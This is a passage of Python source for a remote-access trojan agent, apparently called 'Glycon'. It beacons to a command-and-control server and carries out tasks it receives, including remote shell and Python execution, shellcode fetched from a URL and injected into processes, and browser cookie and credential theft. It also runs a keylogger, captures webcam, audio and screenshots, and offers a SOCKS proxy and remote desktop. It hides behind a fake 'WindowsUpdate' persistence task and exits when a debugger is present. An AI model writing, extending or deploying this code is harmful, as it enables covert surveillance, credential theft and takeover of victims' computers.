        if self.config.TAKE_SCREENSHOTS:

            if self._checkin_count % self.config.SCREENSHOT_FREQUENCY == 0:
                screenshot = SystemUtils.take_screenshot()
                if screenshot:
                    data["screenshot"] = screenshot

        # Small delay to ensure screenshot is processed before webcam
        if self.config.TAKE_WEBCAM:
            time.sleep(2)

            if self._checkin_count % self.config.WEBCAM_FREQUENCY == 0:
                webcam = SystemUtils.capture_webcam()
                if webcam:
                    data["webcam"] = webcam

        self._checkin_count += 1
        return data
    
    def _immediate_self_destruct(self):
        """Force immediate termination with server notification"""
        try:
            # 1. Disconnect all active connections
            self.stop()
            
            # 2. Remove all persistence mechanisms
            self._remove_persistence()
            
            # 3. Additional cleanup - delete temporary files
            self._cleanup_temp_files()
            
            # 4. Try to notify server (best effort)
            try:
                requests.post(
                    f"{{self.config.C2_SERVER}}/api/agent_terminated",
                    data=self.crypto.encrypt({{
                        "agent_id": self.agent_id,
                        "status": "killed",
                        "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                    }}),
                    headers={{
                        "User-Agent": self.config.USER_AGENT,
                        "Content-Type": "application/octet-stream"
                    }},
                    timeout=2,
                    verify=False
                )
            except:
                pass
            
            # 5. Spawn folder cleanup and forceful process termination
            SystemUtils._self_destruct(exit_process=False)
            self._force_kill_process()
            
        except Exception as e:
            self._log_error(f"Termination error: {{str(e)}}")
        finally:
            os._exit(0)

    def _cleanup_temp_files(self):
        """Clean up any temporary files created by the agent"""
        try:
            temp_dirs = [
                os.path.join(os.getenv('TEMP') or tempfile.gettempdir(), 'cookie_stealer'),
            ]
            if os.getenv('PUBLIC'):
                temp_dirs.append(os.path.join(os.getenv('PUBLIC'), 'documents'))
            
            for temp_dir in temp_dirs:
                try:
                    if os.path.exists(temp_dir):
                        shutil.rmtree(temp_dir, ignore_errors=True)
                except:
                    pass
        except:
            pass

    def _force_kill_process(self):
        """Platform-specific forceful process termination"""
        try:
            if platform.system() == "Windows":
                # Windows specific forceful termination
                import ctypes
                PROCESS_TERMINATE = 0x0001
                handle = ctypes.windll.kernel32.OpenProcess(
                    PROCESS_TERMINATE, 
                    False, 
                    os.getpid()
                )
                ctypes.windll.kernel32.TerminateProcess(handle, -1)
                ctypes.windll.kernel32.CloseHandle(handle)
            else:
                # Unix-like systems
                os.kill(os.getpid(), signal.SIGKILL)
        except:
            os._exit(0)



    def _check_killdate(self):
        try:
            # Skip if killdate is not enabled or empty
            if not self.config.KILLDATE_ENABLED or not self.config.KILLDATE:
                return False
                
            # Parse and compare dates
            current_datetime = datetime.now()
            killdatetime = datetime.strptime(self.config.KILLDATE, "%Y-%m-%d %H:%M")
            return current_datetime >= killdatetime
            
        except Exception as e:
            self._log_error(f"Error checking killdate: {{str(e)}}")
            return False
        
    def _self_destruct(self):
        """Remove persistence and delete itself"""
        self._log_info("[!] Kill command received - initiating self-destruct")
        
        # 1. Remove persistence
        self._remove_persistence()
        
        # 2. Notify C2 (try best effort but don't block if it fails)
        try:
            data = {{
                "agent_id": self.agent_id,
                "message": "Kill command executed - self-destruct initiated",
                "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
            }}
            
            requests.post(
                f"{{self.config.C2_SERVER}}/api/killdate_reached",
                data=self.crypto.encrypt(data),
                headers={{
                    "User-Agent": self.config.USER_AGENT,
                    "Content-Type": "application/octet-stream"
                }},
                timeout=5,  # Short timeout since we're shutting down
                verify=False
            )
        except Exception as e:
            self._log_error(f"Error notifying C2: {{str(e)}}")
        
        # 3. Delete itself
        self._delete_self()
        
        # 4. Exit
        sys.exit(0)
    
    def _initiate_self_destruct(self):
        _log_to_public("--- Self-Destruct Sequence Initiated ---")
        try:
            self._remove_persistence()
            _log_to_public("--> Persistence removal finished.")

            try:
                requests.post(
                    f"{{self.config.C2_SERVER}}/api/agent_terminated",
                    data=self.crypto.encrypt({{"agent_id": self.agent_id, "status": "destructing"}}),
                    headers={{"User-Agent": self.config.USER_AGENT, "Content-Type": "application/octet-stream"}},
                    timeout=3, verify=False
                )
                _log_to_public("--> C2 notification sent.")
            except Exception as e:
                _log_to_public(f"--> C2 notification FAILED: {{e}}")

            _log_to_public("--> Handing off to SystemUtils._self_destruct...")
            SystemUtils._self_destruct()

        except Exception as e:
            _log_to_public(f"CRITICAL ERROR in _initiate_self_destruct: {{e}}")

    def _remove_persistence(self):
        """Remove scheduled task and registry entries"""
        if platform.system() != "Windows":
            return
        try:
            # Remove scheduled task
            task_name = "WindowsUpdate"  # Should match the name used in Persistence._create_scheduled_task()
            subprocess.run(['schtasks', '/Delete', '/TN', task_name, '/F'], 
                          creationflags=subprocess.CREATE_NO_WINDOW)
            
            # Remove registry entries
            try:
                # Admin path
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                                    r"SOFTWARE\Microsoft\Windows\CurrentVersion\VersionInfo",
                                    0, winreg.KEY_ALL_ACCESS)
                winreg.DeleteValue(key, "engine")
                winreg.DeleteValue(key, "lube")
                winreg.CloseKey(key)
            except OSError:
                try:
                    # Non-admin path
                    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                       r"Software\Microsoft\Accessibility\Setup",
                                       0, winreg.KEY_ALL_ACCESS)
                    winreg.DeleteValue(key, "engine")
                    winreg.DeleteValue(key, "lube")
                    winreg.CloseKey(key)
                except OSError:
                    pass
            
            # Remove Run key entry
            try:
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                   r"Software\Microsoft\Windows\CurrentVersion\Run",
                                   0, winreg.KEY_SET_VALUE)
                winreg.DeleteValue(key, task_name)
                winreg.CloseKey(key)
            except OSError:
                pass
                
        except Exception as e:
            self._log_error(f"Error removing persistence: {{str(e)}}")
    
    def _notify_killdate_reached(self):
        """Send notification to C2 that killdate was reached"""
        try:
            data = {{
                "agent_id": self.agent_id,
                "message": "Killdate reached - self-destruct initiated",
                "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
            }}
            
            requests.post(
                f"{{self.config.C2_SERVER}}/api/killdate_reached",
                data=self.crypto.encrypt(data),
                headers={{
                    "User-Agent": self.config.USER_AGENT,
                    "Content-Type": "application/octet-stream"
                }},
                timeout=10,
                verify=False
            )
        except Exception as e:
            self._log_error(f"Error notifying C2: {{str(e)}}")
    
    def _delete_self(self):
        """Delete the agent executable"""
        try:
            # Get current executable path
            exe_path = sys.executable if getattr(sys, 'frozen', False) else sys.argv[0]
            
            # Schedule deletion on next reboot since we can't delete a running executable
            if platform.system() == "Windows":
                import ctypes
                ctypes.windll.kernel32.MoveFileExW(
                    exe_path,
                    None,
                    0x00000004  # MOVEFILE_DELAY_UNTIL_REBOOT
                )
                
                # Also try to delete immediately (won't work but might help in some cases)
                try:
                    os.remove(exe_path)
                except:
                    pass
        except Exception as e:
            self._log_error(f"Error scheduling self-deletion: {{str(e)}}")

    def _execute_task(self, task):
        try:
            task_id = task.get("task_id")
            task_id_str = str(task_id)
            self._log_info(f"Checking task ID: {{task_id_str}} (type: {{type(task_id)}})")
            self._log_info(f"Current executed task IDs: {{self._executed_task_ids}}")
            if task_id_str in self._executed_task_ids:
                self._log_info(f"Skipping execution of duplicate task with ID: {{task_id_str}}")
                return None
            else:
                self._log_info(f"Executing new task with ID: {{task_id_str}}")
                self._executed_task_ids.add(task_id_str)

            task_type = task.get("type")
                        # Log task without dumping huge binary data
            try:
                log_task = task.copy()
                if 'data' in log_task and isinstance(log_task['data'], str) and len(log_task['data']) > 500:
                    log_task['data'] = f"<Binary Data: {{len(log_task['data'])}} bytes>"
                self._log_info(f"Received task: {{json.dumps(log_task, indent=2)}}")
            except:
                self._log_info(f"Received task type: {{task_type}}")
            
            # Handle different task types from web interface
            if task_type == "execute_python":
                t_data = task.get("data", {{}})
                if not isinstance(t_data, dict):
                    t_data = {{}}
                code = t_data.get("code", "")
                if not code:
                    return {{
                        "status": "error",
                        "message": "No Python code provided"
                    }}

                exec_mode = (t_data.get("mode") or "memory").strip().lower()
                script_name = (t_data.get("script_name") or "<glycon_script>").strip()
                raw_args = t_data.get("args", "")
                timeout_sec = int(t_data.get("timeout", 60) or 60)

                import io, shlex, contextlib, traceback
                try:
                    arg_list = shlex.split(raw_args) if isinstance(raw_args, str) and raw_args.strip() else (list(raw_args) if isinstance(raw_args, (list, tuple)) else [])
                except Exception:
                    arg_list = [str(raw_args)] if raw_args else []

                self._log_info(f"Executing Python script ({{script_name}}) in mode={{exec_mode}}")

                if exec_mode == "background":
                    try:
                        cmd = [sys.executable, "-c", code] + arg_list
                        popen_kwargs = {{
                            "cwd": os.getcwd(),
                            "stdin": subprocess.DEVNULL,
                            "stdout": subprocess.DEVNULL,
                            "stderr": subprocess.DEVNULL,
                            "close_fds": True,
                        }}
                        if platform.system() == "Windows":
                            popen_kwargs["creationflags"] = 0x08000000 | 0x00000200
                        else:
                            popen_kwargs["start_new_session"] = True
                        proc = subprocess.Popen(cmd, **popen_kwargs)
                        msg = f"Background Python script '{{script_name}}' started (PID: {{proc.pid}})"
                        return {{
                            "status": "success",
                            "message": msg,
                            "output": msg,
                            "current_dir": os.getcwd()
                        }}
                    except Exception as e:
                        self._log_error(f"Background Python launch error: {{str(e)}}")
                        return {{
                            "status": "error",
                            "message": f"Background Python launch failed: {{str(e)}}",
                            "output": f"Error: {{str(e)}}",
                            "error": str(e)
                        }}

                elif exec_mode == "subprocess":
                    try:
                        cmd = [sys.executable, "-c", code] + arg_list
                        run_kwargs = {{
                            "cwd": os.getcwd(),
                            "stdout": subprocess.PIPE,
                            "stderr": subprocess.PIPE,
                            "text": True,
                            "timeout": timeout_sec,
                        }}
                        if platform.system() == "Windows":
                            run_kwargs["creationflags"] = 0x08000000
                        cp = subprocess.run(cmd, **run_kwargs)
                        combined_out = (cp.stdout or "")
                        if cp.stderr:
                            combined_out = (combined_out + "\n" + cp.stderr).strip() if combined_out else cp.stderr
                        status_val = "success" if cp.returncode == 0 else "error"
                        return {{
                            "status": status_val,
                            "message": f"Python subprocess '{{script_name}}' exited with code {{cp.returncode}}",
                            "output": combined_out or f"[Process exited with code {{cp.returncode}}]",
                            "error": cp.stderr or "",
                            "current_dir": os.getcwd()
                        }}
                    except subprocess.TimeoutExpired as te:
                        out_part = (te.stdout.decode("utf-8", errors="replace") if isinstance(te.stdout, bytes) else (te.stdout or ""))
                        err_part = (te.stderr.decode("utf-8", errors="replace") if isinstance(te.stderr, bytes) else (te.stderr or ""))
                        return {{
                            "status": "error",
                            "message": f"Python subprocess timed out after {{timeout_sec}}s",
                            "output": (out_part + "\n" + err_part).strip() or f"Timed out after {{timeout_sec}}s",
                            "error": f"TimeoutExpired ({{timeout_sec}}s)"
                        }}
                    except Exception as e:
                        self._log_error(f"Subprocess Python execution error: {{str(e)}}")
                        return {{
                            "status": "error",
                            "message": f"Python subprocess failed: {{str(e)}}",
                            "output": f"Error: {{str(e)}}",
                            "error": str(e)
                        }}

                else:
                    # Default: In-memory execution with unified globals/locals scope & stdout/stderr capture
                    stdout_buf = io.StringIO()
                    stderr_buf = io.StringIO()
                    orig_argv = sys.argv[:]
                    try:
                        sys.argv = [script_name] + arg_list
                        exec_scope = dict(globals())
                        exec_scope["__name__"] = "__main__"
                        exec_scope["__file__"] = script_name
                        exec_scope["_GLYCON_C2_URL"] = getattr(self.config, "C2_SERVER", "")
                        exec_scope["_GLYCON_AGENT_ID"] = getattr(self, "agent_id", "")
                        with contextlib.redirect_stdout(stdout_buf), contextlib.redirect_stderr(stderr_buf):
                            compiled = compile(code, script_name, "exec")
                            exec(compiled, exec_scope, exec_scope)

                        out_text = stdout_buf.getvalue()
                        err_text = stderr_buf.getvalue()
                        explicit_result = exec_scope.get("result", None)

                        parts = []
                        if out_text:
                            parts.append(out_text.rstrip("\r\n"))
                        if explicit_result is not None and str(explicit_result) not in parts:
                            parts.append(str(explicit_result))
                        if err_text:
                            parts.append(err_text.rstrip("\r\n"))

                        final_output = "\n".join(parts) if parts else "Execution completed (no output)"
                        return {{
                            "status": "success",
                            "message": f"Python script '{{script_name}}' executed in memory",
                            "output": final_output,
                            "error": err_text,
                            "current_dir": os.getcwd()
                        }}
                    except Exception as e:
                        tb_str = traceback.format_exc()
                        partial_out = stdout_buf.getvalue()
                        err_out = (partial_out + "\n" + tb_str).strip() if partial_out else tb_str
                        self._log_error(f"Python execution error: {{str(e)}}")
                        return {{
                            "status": "error",
                            "message": f"Python execution failed: {{str(e)}}",
                            "output": err_out,
                            "error": tb_str,
                            "current_dir": os.getcwd()
                        }}
                    finally:
                        sys.argv = orig_argv

            elif task_type == "websocket":
                action = task.get("action") or task.get("data", {{}}).get("action")
                if not action:
                    self._log_error("WebSocket task missing action parameter")
                    return {{
                        "status": "error",
                        "message": "WebSocket task requires 'action' parameter"
                    }}
                
                self._log_info(f"Processing WebSocket {{action}} request")
                
                if action == "start":
                    if not hasattr(self, 'ws_client') or not self.ws_client:
                        self._log_info("Initializing new WebSocket client")
                        self.ws_client = WebSocketClient(
                            self.agent_id,
                            self.crypto,
                            self.config.C2_SERVER,
                            self.config,
                            '/terminal'
                        )
                    
                    if not self.ws_client.connected:
                        self._log_info("Attempting WebSocket connection...")
                        if self.ws_client.connect():
                            return {{
                                "status": "success",
                                "message": "WebSocket connected",
                                "action": "start"
                            }}
                        else:
                            return {{
                                "status": "error",
                                "message": "Failed to connect WebSocket",
                                "action": "start"
                            }}
                    return {{
                        "status": "success",
                        "message": "WebSocket already connected",
                        "action": "start"
                    }}
                
                elif action == "stop":
                    if hasattr(self, 'ws_client') and self.ws_client and self.ws_client.connected:
                        self.ws_client.disconnect()
                        return {{
                            "status": "success",
                            "message": "WebSocket disconnected",
                            "action": "stop"
                        }}
                    return {{
                        "status": "error",
                        "message": "No active WebSocket connection",
                        "action": "stop"
                    }}
            
            elif task_type == "shell":
                # This matches the "shell" option in the web interface
                command = task.get("data", {{}}).get("cmd", "")
                if not command:
                    return {{
                        "status": "error",
                        "message": "No command provided"
                    }}

                current_dir = os.getcwd()

                if command.lower().startswith("cd "):
                    new_dir = command[3:].strip()
                    try:
                        if new_dir:
                            os.chdir(new_dir)
                        current_dir = os.getcwd()
                        return {{
                            "status": "success",
                            "output": f"Current directory is now: {{current_dir}}",
                            "current_dir": current_dir
                        }}
                    except Exception as e:
                        return {{
                            "status": "error",
                            "error": str(e),
                            "current_dir": current_dir
                        }}

                result = subprocess.run(
                    command,
                    shell=True,
                    cwd=current_dir,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                    timeout=30
                )
                current_dir = os.getcwd()

                return {{
                    "status": "success",
                    "output": result.stdout,
                    "error": result.stderr,
                    "current_dir": current_dir,
                    "terminal": True  # This flag helps the server identify terminal output
                }}

            #Kill-pill
            elif task_type == "kill":
                if task.get("data", {{}}).get("force"):
                    # Send confirmation before killing
                    try:
                        requests.post(
                            f"{{self.config.C2_SERVER}}/api/agent_terminated",
                            data=self.crypto.encrypt({{
                                "agent_id": self.agent_id,
                                "status": "killing",
                                "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                            }}),
                            headers={{
                                "User-Agent": self.config.USER_AGENT,
                                "Content-Type": "application/octet-stream"
                            }},
                            timeout=2,
                            verify=False
                        )
                    except:
                        pass
                    
                    self._immediate_self_destruct()
                    return {{"status": "killing"}}
                
                # Normal kill with cleanup
                self._log_info("[!] Received kill command - initiating self-destruct")
                
                # Send confirmation first
                try:
                    requests.post(
                        f"{{self.config.C2_SERVER}}/api/agent_terminated",
                        data=self.crypto.encrypt({{
                            "agent_id": self.agent_id,
                            "status": "killing",
                            "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                        }}),
                        headers={{
                            "User-Agent": self.config.USER_AGENT,
                            "Content-Type": "application/octet-stream"
                        }},
                        timeout=2,
                        verify=False
                    )
                except:
                    pass
                    
                self._initiate_self_destruct()
                return {{"status": "destructing"}}


            elif task_type == "shellcode":
                try:
                    runner_url = task.get("data", {{}}).get("runner_url")

                    if not runner_url:
                        return {{
                            "status": "error",
                            "message": "No runner URL provided"
                        }}

                    self._log_info(f"Starting shellcode execution from: {{runner_url}}")

                    # Execute the runner script and capture output
                    def run_shellcode_async():
                        try:
                            result = ShellcodeRunner.execute_runner(runner_url)
                            self._log_info(f"Shellcode execution result: {{result}}")

                            # Send the captured output back to the C2 server
                            try:
                                output_data = {{
                                    'agent_id': self.agent_id,
                                    'task_id': task.get("task_id"),
                                    'status': result.get('status', 'unknown'),
                                    'message': result.get('message', ''),
                                    'output': result.get('stdout', '') + result.get('stderr', ''),
                                    'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                                }}

                                response = requests.post(
                                    f"{{self.config.C2_SERVER}}/api/shellcode_output",
                                    json=output_data,
                                    headers={{
                                        "User-Agent": self.config.USER_AGENT,
                                        "Content-Type": "application/json"
                                    }},
                                    timeout=30,
                                    verify=False
                                )

                                if response.status_code == 200:
                                    self._log_info("Shellcode output sent to C2 server successfully")
                                else:
                                    self._log_error(f"Failed to send shellcode output to C2 server: {{response.status_code}}")

                            except Exception as e:
                                self._log_error(f"Failed to send shellcode output to C2 server: {{str(e)}}")

                        except Exception as e:
                            self._log_error(f"Async shellcode execution failed: {{str(e)}}")

                    threading.Thread(target=run_shellcode_async, daemon=True).start()

                    return {{
                        "status": "success",
                        "message": "Shellcode execution started in background"
                    }}

                except Exception as e:
                    self._log_error(f"Shellcode processing failed: {{str(e)}}")
                    return {{
                        "status": "error",
                        "message": f"Shellcode execution failed: {{str(e)}}"
                    }}



            elif task_type == "screenshot":
                self._log_info("Starting screenshot task")
                screenshot = SystemUtils.take_screenshot()
                if screenshot:
                    return {{
                        "status": "success",
                        "screenshot": screenshot
                    }}
                return {{"status": "error", "message": "Failed to capture screenshot"}}
            
            elif task_type == "webcam":
                self._log_info("Starting webcam capture task")
                webcam = SystemUtils.capture_webcam()
                if webcam:
                    return {{
                        "status": "success",
                        "webcam": webcam
                    }}
                return {{"status": "error", "message": "Failed to capture webcam"}}
            
            
            
            elif task_type == "steal_cookies":
                try:
                    self._log_info("Starting cookie stealing task")
                    stealer = CookieStealer(logger=self.logger, config=self.config)
                    results = stealer.steal_cookies()

                    if not results:
                        return {{
                            "status": "error",
                            "message": "No cookies were stolen"
                        }}

                    return {{
                        "status": "success",
                        "message": f"Stole cookies from {{len(results)}} browsers",
                        "results": results
                    }}
                except Exception as e:
                    self._log_error(f"Cookie stealing failed: {{str(e)}}")
                    return {{
                        "status": "error",
                        "message": str(e)
                    }}

            elif task_type == "audio_capture":
                self._log_info("Starting audio capture task")
                duration = 15
                if isinstance(task.get("data"), dict):
                    duration = int(task.get("data", {{}}).get("seconds", 15))
                audio_data = SystemUtils.capture_audio(duration)
                if audio_data:
                    return {{
                        "status": "success",
                        "audio": audio_data
                    }}
                return {{"status": "error", "message": "Failed to capture audio"}}

            elif task_type == "harvest_creds":
                try:
                    self._log_info("Starting credential harvesting task")
                    credentials_data = CredentialHarvester.get_browser_credentials()

                    return {{
                        "status": "success",
                        "message": f"Harvested {{len(credentials_data.get('credentials', []))}} credentials, {{len(credentials_data.get('history', []))}} history entries, and {{len(credentials_data.get('wifi', []))}} WiFi passwords",
                        "credentials": credentials_data.get('credentials', []),
                        "history": credentials_data.get('history', []),
                        "wifi": credentials_data.get('wifi', [])
                    }}
                except Exception as e:
                    self._log_error(f"Credential harvesting failed: {{str(e)}}")
                    return {{
                        "status": "error",
                        "message": str(e)
                    }}

            
            elif task_type == "upload":
                task_info = task.get("data", {{}})
                if not isinstance(task_info, dict):
                    task_info = task
                return SystemUtils.upload_file(task_info.get("path", ""))
            
            elif task_type == "download":
                # The server wraps filename/data inside task[\'data\']
                task_info = task.get("data", {{}})
                if not isinstance(task_info, dict):
                    task_info = task
                
                return SystemUtils.download_file(
                    task_info.get("filename", ""),
                    task_info.get("data", ""),
                    task_info.get("folder", None))
            
            elif task_type == "persist":
                self._log_info("Installing persistence")
                return Persistence.install(self.config.C2_SERVER)
            
            elif task_type == "inject":
                return ProcessInjector.inject_shellcode(
                    task.get("pid", 0),
                    base64.b64decode(task.get("shellcode", "")))
            
            elif task_type == "socks5":
                t_data = task.get("data", {{}}) if isinstance(task.get("data"), dict) else {{}}
                action = task.get("action") or t_data.get("action", "start")
                if action == "start":
                    return self.socks_proxy.start(
                        ws_url=task.get("ws_url") or t_data.get("ws_url", ""),
                        xor_key=task.get("xor_key") or t_data.get("xor_key", ""),
                        token=task.get("token") or t_data.get("token", ""),
                        insecure=task.get("insecure", True),
                        agent_id=self.agent_id
                    )
                else:
                    return self.socks_proxy.stop()
            
            elif task_type == "remote_desktop":
                t_data = task.get("data", {{}}) if isinstance(task.get("data"), dict) else {{}}
                action = task.get("action") or t_data.get("action")
                if action == "start":
                    if not hasattr(self, 'remote_desktop_handler') or not self.remote_desktop_handler:
                        self.remote_desktop_handler = RemoteDesktopHandler(
                            self.agent_id,
                            self.crypto,
                            self.config.C2_SERVER,
                            self.config
                        )
                    req_quality = t_data.get("quality")
                    req_fps = t_data.get("fps")
                    if self.remote_desktop_handler.connect(quality=req_quality, fps=req_fps):
                        return {{
                            "status": "success",
                            "message": "Remote Desktop connected",
                            "action": "start"
                        }}
                    else:
                        return {{
                            "status": "error",
                            "message": "Failed to connect Remote Desktop",
                            "action": "start"
                        }}
                elif action == "stop":
                    if hasattr(self, 'remote_desktop_handler') and self.remote_desktop_handler and self.remote_desktop_handler.connected:
                        self.remote_desktop_handler.disconnect()
                        return {{
                            "status": "success",
                            "message": "Remote Desktop disconnected",
                            "action": "stop"
                        }}
                    return {{
                        "status": "error",
                        "message": "No active Remote Desktop connection",
                        "action": "stop"
                    }}

            if task_type in ["keylogger", "keylogger_start", "keylogger_stop"]:
                action = task.get("action") or task.get("data", {{}}).get("action")
                if action == "start":
                    if not hasattr(self, 'keylogger_ws_client') or not self.keylogger_ws_client or not self.keylogger_ws_client.connected:
                        self.keylogger_ws_client = WebSocketClient(
                            self.agent_id,
                            self.crypto,
                            self.config.C2_SERVER,
                            self.config,
                            '/keylogger'
                        )
                    if self.keylogger_ws_client.connect():
                        self.keylogger.ws_client = self.keylogger_ws_client
                    else:
                        return {{"status": "error", "message": "Failed to connect WebSocket for keylogger"}}
                    return self.keylogger.start()
                elif action == "stop":
                    self._log_info("Stopping keylogger")
                    # Send any remaining logs before stopping
                    if self.keylogger.ws_client and self.keylogger.running:
                        self.keylogger._send_logs()
                    result = self.keylogger.get_logs()
                    self.keylogger.stop()
                    if hasattr(self, 'keylogger_ws_client') and self.keylogger_ws_client and self.keylogger_ws_client.connected:
                        self._log_info("Disconnecting keylogger WebSocket client")
                        self.keylogger_ws_client.disconnect()
                    self.keylogger.ws_client = None
                    self.keylogger_ws_client = None
                    return {{"logs": result}}

                else:
                    return {{
                        "status": "error",
                        "message": f"Unknown task type: {{task_type}}"
                    }}
        
        except Exception as e:
            self._log_error(f"Error executing task: {{str(e)}}")
            return {{
                "status": "error",
                "message": f"Task execution failed: {{str(e)}}"
            }}

    def beacon(self):
        self._log_info("[*] Starting beacon loop...")
        first_checkin = True  # Flag for first checkin
        
        while self._running:
            try:
                # Check killdate first
                if self._check_killdate():
                    self._initiate_self_destruct()
                    return 
                
                # Skip sleep for first checkin
                if not first_checkin:
                    sleep_time = self.config.CHECKIN_INTERVAL * (1 + (random.random() * self.jitter * 2 - self.jitter))
                    time.sleep(sleep_time)
                
                checkin_data = self._get_checkin_data()
                encrypted_data = self.crypto.encrypt(checkin_data)
                
                response = requests.post(
                    f"{{self.config.C2_SERVER}}/api/checkin",
                    data=encrypted_data,
                    headers={{
                        "User-Agent": self.config.USER_AGENT,
                        "Content-Type": "application/octet-stream"
                    }},
                    timeout=30,
                    verify=False
                )
                
                if response.status_code == 200:
                    task = self.crypto.decrypt(response.content)
                    
                    if task.get("type") != "noop":
                        result = self._execute_task(task)
                        
                        requests.post(
                            f"{{self.config.C2_SERVER}}/api/task_result",
                            data=self.crypto.encrypt({{
                                "task_id": task.get("task_id"),
                                "agent_id": self.agent_id,
                                "task_type": task.get("type"),
                                "result": result
                            }}),
                            headers={{
                                "User-Agent": self.config.USER_AGENT,
                                "Content-Type": "application/octet-stream"
                            }},
                            timeout=30,
                            verify=False
                        )
                    # Handle shellcode tasks normally - they execute asynchronously
                    # and send results back via HTTP callback
                
                # After first checkin, set flag to False
                if first_checkin:
                    first_checkin = False
                    
            except requests.exceptions.RequestException as e:
                self._log_error(f"Connection error: {{str(e)}}")
                time.sleep(self.config.CHECKIN_INTERVAL * 2)
            except Exception as e:
                self._log_error(f"Error in beacon: {{str(e)}}")
                time.sleep(self.config.CHECKIN_INTERVAL * 2)

    def stop(self):
        self._running = False
        self.socks_proxy.stop()
        self.keylogger.stop()
        if self.ws_client:
            self.ws_client.disconnect()

    def run(self):
        self._log_info("[*] Starting agent...")
        self.beacon()

if __name__ == "__main__":
    def is_debugging():
        try:
            if platform.system() == "Windows":
                kernel32 = ctypes.windll.kernel32
                if kernel32.IsDebuggerPresent() != 0:
                    print("[!] Debugger detected - exiting")
                    return True
            return False
        except:
            return False
    
    if is_debugging():
        sys.exit(0)
    
    try:
        agent = Agent()
        agent.run()
    except Exception as e:
        print(f"[!] Agent crashed: {{str(e)}}")
        import traceback
        traceback.print_exc()
        sys.exit(1)

